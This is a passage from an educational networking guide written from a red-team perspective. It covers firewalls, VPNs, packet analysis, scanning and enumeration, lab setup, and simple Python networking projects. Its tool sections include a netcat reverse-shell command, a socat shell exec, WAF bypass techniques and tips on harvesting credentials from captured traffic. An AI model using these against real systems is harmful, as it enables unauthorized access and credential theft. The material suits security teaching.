2. STP prevents loops, but is open to manipulation since there's no BPDU authentication
3. Port Security limits the number/list of MACs
4. BPDU Guard + Port Security + disabling DTP = the basics of Layer 2 hardening

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 19. Firewalls

### Packet Filtering Firewall

**What it is:** First-generation firewall — checks each packet individually, independent of previous packets (stateless)

```
Rule: DENY  TCP  ANY → 192.168.1.10:23
Rule: ALLOW TCP  ANY → 192.168.1.10:443
```

**Weakness:** Doesn't know the packet's context — open to IP spoofing.

```bash
iptables -A INPUT -p tcp --dport 23 -j DROP
iptables -A INPUT -p tcp --dport 443 -j ACCEPT
```

### Stateful Firewall

**What it is:** A firewall that stores each connection's state (state table) in memory

**Example scenario:**
```
1. Internal host → external server: SYN — OUTBOUND, recorded in state table
2. External server → internal host: SYN-ACK — matching entry exists, allowed
3. Unknown external host → internal host: SYN-ACK (unsolicited) — REJECTED
```

```bash
iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT
iptables -A INPUT -m state --state NEW -p tcp --dport 443 -j ACCEPT
iptables -A INPUT -j DROP
```

### NGFW (Next-Generation Firewall)

**Additional features:**

| Feature | Function |
|---|---|
| **Application Awareness** | Recognizes traffic regardless of port |
| **DPI** | Also inspects the payload |
| **Integrated IPS** | Detects exploit signatures in real time |
| **User identification** | Integration with AD |
| **SSL/TLS Inspection** | Decrypts encrypted traffic to inspect it |

**Examples:** Palo Alto, Fortinet, Cisco Firepower

### WAF (Web Application Firewall)

**What it is:** A firewall designed to protect Layer 7/web application traffic

**What it detects:** SQL Injection, XSS, path traversal, abnormal request frequency

**Types:**

| Type | Deployment | Example |
|---|---|---|
| **Network-based** | Physical appliance | F5, Imperva |
| **Host-based** | On the server itself | ModSecurity |
| **Cloud-based** | Through a provider | Cloudflare, AWS WAF |

**WAF Bypass techniques:**

| Technique | Example |
|---|---|
| Case manipulation | `SELECT` → `SeLeCt` |
| Comment injection | `UNION/**/SELECT` |
| Encoding | `%27` (URL-encoded), double encoding |
| HTTP Parameter Pollution | Sending the same parameter twice |

```bash
wafw00f https://example.com
```

**Important note:** A WAF isn't the last line of defense — it's one layer of a defense-in-depth strategy.

### 📊 Summary Table

| Firewall Type | OSI Layer | Main Difference | Weakness |
|---|---|---|---|
| Packet Filtering | 3/4 | Stateless | Open to spoofing |
| Stateful | 3/4 | Tracks connection state | Doesn't see the application level |
| NGFW | 3-7 | DPI, app-awareness, IPS | Complex, expensive |
| WAF | 7 | Web applications only | Signature bypass possible |

### 🎯 Red Team Perspective

```bash
nmap -sA 192.168.1.10        # ACK scan — stateful firewall detection
wafw00f https://example.com   # WAF identification
```

### ✅ Key takeaways

1. Packet filtering = stateless, simple; Stateful = tracks connection state
2. NGFW = stateful + DPI + app-awareness + IPS
3. WAF = specific to Layer 7, against SQLi/XSS
4. No single firewall alone is enough — defense in depth is fundamental

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 20. VPN (Virtual Private Network)

### What a VPN Is

A technology that creates an encrypted **tunnel** between two points over an untrusted network. Goal: confidentiality, integrity, authentication.

**Use cases:** Site-to-Site, Remote Access

### IPSec (Internet Protocol Security)

**Components:**

| Component | Function | Protocol No |
|---|---|---|
| **AH** | Integrity + authentication, no encryption | 51 |
| **ESP** | Encryption + authentication | 50 |
| **IKE** | Key exchange | UDP 500 |
| **NAT-T** | Keeping IKE/ESP working behind NAT | UDP 4500 |

**Modes:**

| Mode | What's encrypted | Use |
|---|---|---|
| **Transport Mode** | Only the payload | Host-to-host |
| **Tunnel Mode** | The entire original IP packet | Site-to-site (most common) |

```bash
ipsec statusall
```

### OpenVPN

**Features:** TCP/UDP (default UDP 1194), TUN/TAP interface, certificate-based authentication (PKI)

```bash
openvpn --config client.ovpn
```

### WireGuard

**The most modern, minimalist VPN protocol:**

| Feature | WireGuard | OpenVPN/IPSec |
|---|---|---|
| Code size | ~4,000 lines | ~100,000+ lines |
| Speed | Kernel-space | User-space (slower) |
| Cryptography | Fixed suite | Multiple choices (risk of mistakes) |

**Cryptography:** Curve25519, ChaCha20, Poly1305, BLAKE2s

```
[Interface]
PrivateKey = <private_key>
Address = 10.0.0.2/24

[Peer]
PublicKey = <server_public_key>
Endpoint = vpn.example.com:51820
AllowedIPs = 0.0.0.0/0
```

### SSL VPN

**What it is:** A type of VPN using the TLS mechanism, running over port 443

| Type | How it works | Example |
|---|---|---|
| **Clientless** | Portal through a browser | Simple web portal |
| **Client-based** | Dedicated client, full network access | Cisco AnyConnect, FortiClient |

**🎯 Importance for red teams:** SSL VPN concentrators are historically known for serious RCE/credential-leak vulnerabilities — often an **initial access vector**.

```bash
nmap -sV -p 443 vpn.example.com
```

### Split Tunnel vs Full Tunnel

**Split Tunnel:** Only corporate traffic goes through the VPN, the rest goes directly to the internet

**Full Tunnel:** All traffic goes through the VPN, filtered by the corporate firewall/proxy

| | Split Tunnel | Full Tunnel |
|---|---|---|
| Server load | Low | High |
| Overall traffic monitoring | None | Present |
| Risk | The device is a bridge to both worlds at once | Increased latency |

### 🎯 Red Team Perspective

1. **Split Tunnel** — risk of pivoting into the corporate network via a compromised remote device
2. **VPN Gateway** — vendor/version reconnaissance, checking known CVEs

```bash
nmap -sU -p 500,4500 target.com    # IPSec/IKE
nmap -sU -p 1194 target.com         # OpenVPN
nmap -sU -p 51820 target.com        # WireGuard
```

### ✅ Key takeaways

1. IPSec = Layer 3, ESP+AH, the classic choice for site-to-site
2. WireGuard = most modern, fastest, fixed cryptography choice
3. SSL VPN (443) — most practical, but historically the VPN type where RCE is most often found
4. Split tunnel offers convenience, but creates a pivoting risk

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 21. Network Security

### IDS (Intrusion Detection System)

**What it is:** A system that monitors traffic and detects suspicious activity, but doesn't block it itself (passive)

| Type | Deployment | What it sees |
|---|---|---|
| **NIDS** | On a network segment | Traffic of the whole segment |
| **HIDS** | On a specific host | Only that host's activity |

**Detection methods:** Signature-based (fast, accurate, doesn't see 0-days) vs Anomaly-based (can catch unknown attacks, high false positive risk)

### IPS (Intrusion Prevention System)

**What it is:** The active version of IDS — automatically **blocks** suspicious traffic, deployed inline

```
IDS (passive):  Traffic → Switch → [TAP/Mirror] → IDS (only observes)
IPS (active):   Traffic → [IPS - inline] → Target (blocked here)
```

### SIEM Basics

**What it is:** A platform centralizing and correlating logs from all sources

**Functions:** Log Aggregation, Correlation, Alerting, Dashboard/Reporting

**Popular solutions:** Splunk, ELK Stack, IBM QRadar, Microsoft Sentinel, Wazuh

**For red teams:** The presence of a SIEM necessitates "slow, low-profile" (low and slow) techniques.

### NAC (Network Access Control)

**What it is:** A system answering the question of who/what can connect to the network

**802.1X Components:**

```
Supplicant ←→ Authenticator (Switch) ←→ RADIUS Server
```

| Component | Role |
|---|---|
| **Supplicant** | The device wanting to connect |
| **Authenticator** | Switch/AP |
| **Authentication Server** | RADIUS server |

### Zero Trust

**Philosophy:** "Never trust, always verify"

| Traditional ("Castle-and-Moat") | Zero Trust |
|---|---|
| If you're inside = you're trusted | Network position doesn't matter |
| Authenticate once | Separate verification for each resource |

**Core principles:** Least Privilege, Micro-segmentation, Continuous Verification, Identity-centric

### Network Segmentation

**DMZ concept:**

```
Internet → [Firewall] → DMZ (Web server, mail) → [Firewall] → Internal network (DB, AD)
```

**Segmentation levels:** Macro-segmentation, VLAN-based, Micro-segmentation

### Honeypots

**What they are:** Deliberately weak-looking trap systems that don't hold real data

| Type | Interaction | Feature |
|---|---|---|
| **Low-interaction** | Limited | Low risk, less information |
| **High-interaction** | Fully functional | More information, higher management risk |

```bash
docker run -p 2222:2222 cowrie/cowrie
```

### 📊 Summary Table

| Tool/Concept | Main Function |
|---|---|
| IDS | Detects, doesn't block |
| IPS | Detects + blocks |
| SIEM | Centralizes logs |
| NAC | Pre-access verification |
| Zero Trust | Continuous verification |
| Segmentation | Makes lateral movement harder |
| Honeypot | Early warning + threat intel |

### ✅ Key takeaways

1. IDS = alarm (passive), IPS = guard (active)
2. SIEM — makes the "slow and quiet" principle essential for red teams
3. Zero Trust — substantially hardens lateral movement
4. Traffic touching a honeypot is almost always suspicious

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 22. Packet Analysis

### Wireshark

**Interface Structure:**
```
[Packet List]  → each row is one packet
[Packet Details] → all layers of the selected packet
[Packet Bytes]  → raw hex/ASCII view
```

**Capture Filters vs Display Filters:**

| | Capture Filter | Display Filter |
|---|---|---|
| When | Before capturing | After capturing |
| Syntax | BPF | Wireshark syntax |
| Example | `host 192.168.1.10 and port 443` | `ip.addr == 192.168.1.10 && tcp.port == 443` |

### Important Display Filters

```
ip.addr == 192.168.1.10
tcp.port == 80
http
http.request.method == "POST"
dns
tcp.flags.syn == 1 && tcp.flags.ack == 0
tls.handshake.type == 1
arp
frame contains "password"
```

### TCP Stream Analysis

```
Right-click a packet → Follow → TCP Stream
```

**For red teams:** The fastest method for stealing credentials/sessions in unencrypted protocols (HTTP, FTP, Telnet).

### HTTP Analysis

```
Filter: http.request
File → Export Objects → HTTP → Save All
```

### DNS Analysis

```
Filter: dns
Filter: dns.qry.name contains "example"
```

Abnormally long, encoded subdomains — a sign of DNS tunneling.

### TLS Analysis

```
Filter: tls.handshake.type == 1    # ClientHello
```

**SNI** — the domain name appears as plaintext in the ClientHello (when TLS 1.3 ECH is absent).

### tcpdump

```bash
tcpdump -i eth0
tcpdump -i eth0 host 192.168.1.10
tcpdump -i eth0 port 443
tcpdump -i eth0 -w capture.pcap
tcpdump -i eth0 -r capture.pcap
tcpdump -i eth0 -A
tcpdump -i eth0 -nn
```

### tshark

```bash
tshark -i eth0
tshark -r capture.pcap -Y "http.request"
tshark -r capture.pcap -T fields -e ip.src -e ip.dst
tshark -i eth0 -w live.pcap -a duration:60
```

### 📊 Summary — Which Tool When

| Scenario | Tool |
|---|---|
| Deep, visual analysis | Wireshark |
| Quick capture on a server | tcpdump |
| Automation in a script | tshark |

### ✅ Key takeaways

1. Capture filter = before capturing (BPF), Display filter = after capturing
2. TCP Stream — the fastest method for credential/session theft
3. tcpdump = simple, fast; Wireshark = deep visual; tshark = automation
4. Even when TLS encrypts, the SNI still appears as plaintext

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 23. Networking Tools

### 🔌 Connectivity Test

```bash
ping -c 4 8.8.8.8
ping -t 8.8.8.8              # Windows
traceroute -I 8.8.8.8
tracert 8.8.8.8
```

### 🗺️ Address Resolution & Interface

```bash
arp -a
route print                  # Windows
route -n                     # Linux
ip addr show
ip route show
ip link show
ip neigh show
ifconfig eth0
ipconfig /all
ipconfig /flushdns
```

### 📊 Connection/Socket State

```bash
netstat -ant
netstat -tulnp
ss -tan
ss -tulnp
ss -s
```

**Practical difference:** `ss` reads from netlink sockets, so it's much faster than `netstat`.

### 🌐 DNS Lookup Tools

```bash
dig example.com
dig example.com MX
dig +short example.com
nslookup example.com
host example.com
host -t MX example.com
```

**Difference between the three:** `dig` gives the most information/control, `nslookup` is a cross-platform legacy tool, `host` is simplest/fastest.

### 🔍 WHOIS

```bash
whois example.com
whois 93.184.216.34
```

### 📥 Data Transfer / Web

```bash
curl -I https://example.com
curl -X POST -d "user=admin" https://example.com/login
curl -o file.zip https://example.com/file.zip
wget -r -np https://example.com/docs/
wget --mirror https://example.com
```

### 🔌 Raw Socket & Banner Grabbing

```bash
telnet example.com 80
nc -v example.com 80
nc -lvp 4444
nc -e /bin/bash 192.168.1.5 4444
nc -zv 192.168.1.10 20-100
socat TCP-LISTEN:4444,reprisk TCP:192.168.1.10:80
socat - EXEC:/bin/bash
```

**Netcat = "the Swiss Army Knife of TCP/IP":** banner grabbing, port scanning, reverse/bind shell, file transfer.

**socat vs nc:** socat comes with SSL/TLS support, has an advantage in more complex pivot/tunneling scenarios.

### 📊 Summary Table

| Category | Tool | Main Use |
|---|---|---|
| Connectivity | `ping`, `traceroute` | Is the host alive |
| Interface/Routing | `ip`, `ifconfig`, `route` | IP configuration |
| Socket State | `netstat`, `ss` | Open ports |
| DNS | `dig`, `nslookup`, `host` | Domain ↔ IP |
| Domain Info | `whois` | Registration |
| Web/Transfer | `curl`, `wget` | HTTP requests, files |
| Raw Socket | `nc`, `socat`, `telnet` | Banner grab, shell |

### 🎯 Red Team Quick Reference

```bash
ping -c 2 target.com
traceroute target.com
ss -tulnp
nc -v target.com 22
dig target.com
whois target.com
nc -zv target.com 1-1000
```

### ✅ Key takeaways

1. `ip`/`ss` — the modern Linux standard; `ifconfig`/`netstat` — old, still widespread
2. `dig` is the most detailed DNS tool
3. Netcat = "the Swiss Army knife" — banner grab, scan, shell, file transfer
4. `socat` = netcat + SSL/TLS

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 24. Scanning & Enumeration

### Host Discovery

```bash
nmap -sn 192.168.1.0/24
nmap -sn -PR 192.168.1.0/24    # ARP ping (most reliable on a LAN)
```

### Port Scanning

| Scan | Flag | How it works |
|---|---|---|
| **TCP Connect** | `-sT` | Full handshake, doesn't require root |
| **SYN Scan** | `-sS` | "Stealth", most commonly used |
| **UDP Scan** | `-sU` | Slow, important for finding DNS/SNMP |
| **FIN Scan** | `-sF` | Tricks stateless firewalls |
| **XMAS Scan** | `-sX` | FIN+PSH+URG |
| **NULL Scan** | `-sN` | No flags at all |

```bash
nmap -sS -p- 192.168.1.10
nmap -sV -sC 192.168.1.10
nmap -A 192.168.1.10
nmap -T4 192.168.1.10
```

### Service Enumeration & Banner Grabbing

```bash
nmap -sV --version-intensity 5 192.168.1.10
nc -v 192.168.1.10 22
searchsploit openssh 8.2
```

### OS Detection

```bash
nmap -O 192.168.1.10
```

| Default TTL | Likely OS |
|---|---|
| 64 | Linux/Unix |
| 128 | Windows |
| 255 | Cisco/network devices |

### SMB Enumeration

```bash
smbclient -L //192.168.1.10 -N
enum4linux -a 192.168.1.10
crackmapexec smb 192.168.1.0/24
```

### SNMP Enumeration

```bash
snmpwalk -v2c -c public 192.168.1.10
onesixtyone 192.168.1.0/24 public
```

### 🛠️ Main Tools

**Nmap** — the industry standard tool, the most extensive script library (`--script`)

**RustScan** — very fast, passes results to Nmap:
```bash
rustscan -a 192.168.1.10 -- -sV -sC
```

**Masscan** — the fastest, for large-scale initial discovery:
```bash
masscan 192.168.1.0/24 -p1-65535 --rate=10000
```

### 📊 Tool Selection

| Scenario | Tool |
|---|---|
| Find live hosts across an entire /24 | `nmap -sn` / ARP scan |
| Scan all ports in under a minute | `rustscan` / `masscan` |
| Deep, accurate analysis | `nmap -sV -sC -A` |
| SMB/AD reconnaissance | `enum4linux`, `crackmapexec` |
| SNMP vulnerability check | `snmpwalk`, `onesixtyone` |

### 🎯 Typical Pentest Flow

```bash
# 1. Host discovery
nmap -sn 192.168.1.0/24

# 2. Fast full-port scan
rustscan -a 192.168.1.10 -- -sV -sC

# 3. Deep analysis
nmap -A -p- 192.168.1.10

# 4. If SMB is present
enum4linux -a 192.168.1.10

# 5. Exploit search
searchsploit [service] [version]
```

### ✅ Key takeaways

1. Host discovery → Port scan → Service/Version → OS detection
2. SYN scan (`-sS`) is the most commonly used "stealth" method
3. RustScan/Masscan = speed, Nmap = accuracy
4. SMB (445) and SNMP (161) — the services that leak the most information

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 25. Networking Labs

### Cisco Packet Tracer

Cisco's official, free simulation tool. Simulates only Cisco devices, no real OS/network stack — ideal for fundamental concepts (VLAN, routing, subnetting).

### GNS3

An open-source platform that emulates real Cisco IOS images. Integrates directly with Wireshark.

```
Right-click on a link → Start capture → Wireshark opens automatically
```

### EVE-NG

Combines images from multiple vendors (Cisco, Juniper, Palo Alto, Fortinet) in the same topology. More stable for large, complex topologies.

### VirtualBox / VMware

**Networking modes:**

| Mode | Behavior |
|---|---|
| **NAT** | The VM goes out to the internet, isn't visible from outside (default) |
| **Bridged** | The VM appears as a real device |
| **Host-Only** | Connection only with the host, no internet |
| **Internal Network** | Only between VMs on the same internal network (safest choice) |

**Practical rule:** Use **Internal Network** or **Host-Only** when building pentest labs.

### Kali Linux

A Debian-based distribution shipping with 600+ pentest tools (Nmap, Wireshark, Metasploit, Burp Suite, etc.).

```bash
sudo apt update && sudo apt full-upgrade -y
```

### Windows Server

Plays the target machine role in a lab for setting up roles like AD, DNS, DHCP, IIS.

### Active Directory Lab

**Minimal structure:**
```
1x Windows Server (Domain Controller) — AD DS, DNS role
2-3x Windows 10/11 (workstations joined to the domain)
1x Kali Linux (attacker)
```

**Ready-made lab resource:** `GOAD` (Game of Active Directory) — a free, pre-configured open-source AD lab project.

### 📊 Which Lab, When

| Goal | Tool |
|---|---|
| Subnetting/VLAN/routing basics | Packet Tracer |
| Real router behavior + Wireshark | GNS3 |
| Large, multi-vendor topology | EVE-NG |
| Attacker machine | Kali Linux |
| AD/Windows target | Windows Server |
| Full corporate simulation | AD Lab (GOAD) |

### ✅ Key takeaways

1. Packet Tracer = beginner/CCNA, GNS3/EVE-NG = real firmware
2. Choose the VM networking mode correctly — Internal/Host-Only is safe for pentesting
3. Kali (attacker) + Windows Server/AD (target) — the closest simulation of a real-world red team scenario

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 26. Practical Projects (Python)

### ✅ Subnet Calculator

**Teaches:** Subnetting — calculating the network/broadcast/host range from CIDR

```python
import ipaddress

def subnet_calculator(ip_cidr):
    network = ipaddress.ip_network(ip_cidr, strict=False)
    print(f"Network Address: {network.network_address}")
    print(f"Broadcast Address: {network.broadcast_address}")
    print(f"Subnet Mask: {network.netmask}")
    print(f"First Host: {list(network.hosts())[0]}")
    print(f"Last Host: {list(network.hosts())[-1]}")
    print(f"Total Hosts: {network.num_addresses - 2}")

subnet_calculator("192.168.1.0/26")
```

### Port Scanner

**Teaches:** Ports + TCP — establishing connections at the socket level

```python
import socket

def port_scan(target, ports):
    for port in ports:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(0.5)
        result = sock.connect_ex((target, port))
        if result == 0:
            print(f"Port {port}: OPEN")
        sock.close()

port_scan("192.168.1.10", range(1, 1025))
```

### Network Scanner

**Teaches:** Host Discovery — finding live hosts within a subnet

```python
import subprocess
import ipaddress

def network_scan(subnet):
    network = ipaddress.ip_network(subnet)
    for ip in network.hosts():
        result = subprocess.run(
            ["ping", "-c", "1", "-W", "1", str(ip)],
            stdout=subprocess.DEVNULL
        )
        if result.returncode == 0:
            print(f"{ip} is UP")

network_scan("192.168.1.0/24")
```

### ARP Scanner

**Teaches:** ARP — host discovery at Layer 2

```python
from scapy.all import ARP, Ether, srp

def arp_scan(ip_range):
    arp = ARP(pdst=ip_range)
    ether = Ether(dst="ff:ff:ff:ff:ff:ff")
    packet = ether / arp
    result = srp(packet, timeout=2, verbose=0)[0]
    
    for sent, received in result:
        print(f"IP: {received.psrc}  MAC: {received.hwsrc}")

arp_scan("192.168.1.0/24")
```

### DNS Lookup Tool

**Teaches:** DNS

```python
import dns.resolver

def dns_lookup(domain, record_type="A"):
    try:
        answers = dns.resolver.resolve(domain, record_type)
        for rdata in answers:
            print(f"{domain} {record_type}: {rdata}")
    except Exception as e:
        print(f"Error: {e}")

dns_lookup("example.com", "A")
dns_lookup("example.com", "MX")
```

### HTTP Header Analyzer

**Teaches:** HTTP — header analysis for fingerprinting

```python
import requests

def analyze_headers(url):
    response = requests.get(url)
    print(f"Status Code: {response.status_code}")
    for header, value in response.headers.items():
        print(f"{header}: {value}")
    
    security_headers = ["Strict-Transport-Security", "Content-Security-Policy", "X-Frame-Options"]
    for h in security_headers:
        status = "✅ Present" if h in response.headers else "❌ Missing"
        print(f"{h}: {status}")

analyze_headers("https://example.com")
```

### Packet Sniffer

**Teaches:** Packet Analysis — writing your own mini-Wireshark

```python
from scapy.all import sniff, IP, TCP

def packet_callback(packet):
    if packet.haslayer(IP):
        src = packet[IP].src
        dst = packet[IP].dst
        proto = packet[IP].proto
        print(f"{src} → {dst} | Protocol: {proto}")
        if packet.haslayer(TCP):
            print(f"  Port: {packet[TCP].sport} → {packet[TCP].dport}")

sniff(prn=packet_callback, count=20)
```

### Network Monitor

**Teaches:** Network Security — simple anomaly detection logic

```python
from scapy.all import sniff, IP
from collections import defaultdict

packet_count = defaultdict(int)
THRESHOLD = 50

def monitor(packet):
    if packet.haslayer(IP):
        src = packet[IP].src
        packet_count[src] += 1
        if packet_count[src] > THRESHOLD:
            print(f"⚠️  ALERT: {src} is sending traffic at high frequency! ({packet_count[src]} packets)")

sniff(prn=monitor, timeout=10)
```

### Simple Proxy

**Teaches:** HTTP, Firewall/WAF — intercepting and forwarding traffic

```python
import socket
import threading

def handle_client(client_socket, target_host, target_port):
    target_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    target_socket.connect((target_host, target_port))
    
    def forward(source, destination):
        while True:
            data = source.recv(4096)
            if not data:
                break
            destination.send(data)
    
    threading.Thread(target=forward, args=(client_socket, target_socket)).start()
    threading.Thread(target=forward, args=(target_socket, client_socket)).start()

def start_proxy(listen_port, target_host, target_port):
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind(("0.0.0.0", listen_port))
    server.listen(5)
    print(f"Proxy listening: {listen_port} → {target_host}:{target_port}")
    
    while True:
        client, addr = server.accept()
        handle_client(client, target_host, target_port)

start_proxy(8080, "example.com", 80)
```

### TCP Chat Server / Client

**Teaches:** TCP — server architecture managing multiple clients

**Server:**
```python
import socket
import threading

clients = []

def broadcast(message, sender_socket):
    for client in clients:
        if client != sender_socket:
            client.send(message)

def handle_client(client_socket):
    while True:
        try:
            message = client_socket.recv(1024)
            if not message:
                break
            broadcast(message, client_socket)
        except:
            break
    clients.remove(client_socket)
    client_socket.close()

def start_server():
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind(("0.0.0.0", 9999))
    server.listen(5)
    print("Chat server listening on port 9999...")
    
    while True:
        client_socket, addr = server.accept()
        clients.append(client_socket)
        print(f"New connection: {addr}")
        threading.Thread(target=handle_client, args=(client_socket,)).start()

start_server()
```

**Client:**
```python
import socket
import threading

def receive_messages(sock):
    while True:
        try:
            message = sock.recv(1024).decode()
            print(message)
        except:
            break

def start_client():
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect(("127.0.0.1", 9999))
    
    threading.Thread(target=receive_messages, args=(sock,)).start()
    
    while True:
        message = input()
        sock.send(message.encode())

start_client()
```

### 📊 Projects → Topic Map

| Project | Related topic(s) |
|---|---|
| Subnet Calculator | 5 (Subnetting) |
| Port Scanner | 10, 12 (TCP, Ports) |
| Network/ARP Scanner | 7, 24 (ARP, Discovery) |
| DNS Lookup Tool | 13 (DNS) |
| HTTP Header Analyzer | 15, 16, 19 (HTTP, HTTPS, Firewall) |
| Packet Sniffer/Monitor | 22, 21 (Packet Analysis, Security) |
| Simple Proxy | 15, 19 (HTTP, WAF) |
| TCP Chat | 10 (TCP) |

### 🎯 Recommended Order (For Learning)

```
1. Subnet Calculator      → basic Python + IP logic
2. Port Scanner            → first exposure to sockets
3. DNS Lookup Tool          → using an external library
4. Network Scanner          → subprocess/automation
5. TCP Chat Server/Client   → threading, real-time communication
6. HTTP Header Analyzer      → the `requests` library
7. ARP Scanner               → intro to scapy
8. Packet Sniffer            → deeper into scapy
9. Network Monitor            → sniffer + logic (mini-IDS)
10. Simple Proxy               → managing multiple sockets, the most complex
```

### ✅ Key takeaways

1. `socket` — the foundation of all low-level network programming
2. `scapy` — the most powerful Python library for packet-level work, usually requires root
3. `ipaddress`, `dns.resolver`, `requests` — ready-made libraries
4. Each project turns a previous theoretical topic into "hands-on" experience

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 🎉 Roadmap — 26/26 Topics Completed

| # | Topic | Status |
|---|---|---|
| 1 | Network Fundamentals | ✅ |
| 2 | OSI Model | ✅ |
| 3 | TCP/IP Model | ✅ |
| 4 | IP Addressing | ✅ |
| 5 | Subnetting | ✅ |
| 6 | MAC Addressing | ✅ |
| 7 | ARP | ✅ |
| 8 | Ethernet | ✅ |
| 9 | ICMP | ✅ |
| 10 | TCP | ✅ |
| 11 | UDP | ✅ |
| 12 | Ports | ✅ |
| 13 | DNS | ✅ |
| 14 | DHCP | ✅ |
| 15 | HTTP | ✅ |
| 16 | HTTPS | ✅ |
| 17 | Routing | ✅ |
| 18 | Switching | ✅ |
| 19 | Firewalls | ✅ |
| 20 | VPN | ✅ |
| 21 | Network Security | ✅ |
| 22 | Packet Analysis | ✅ |
| 23 | Networking Tools | ✅ |
| 24 | Scanning & Enumeration | ✅ |
| 25 | Networking Labs | ✅ |
| 26 | Practical Projects (Python) | ✅ |

---

*This document covers networking fundamentals from a cybersecurity/red team perspective. It was prepared for educational purposes — real-world use of any pentest tools/techniques described here should only take place in authorized, legal scenarios (your own lab, a CTF, or a pentest with written permission).*
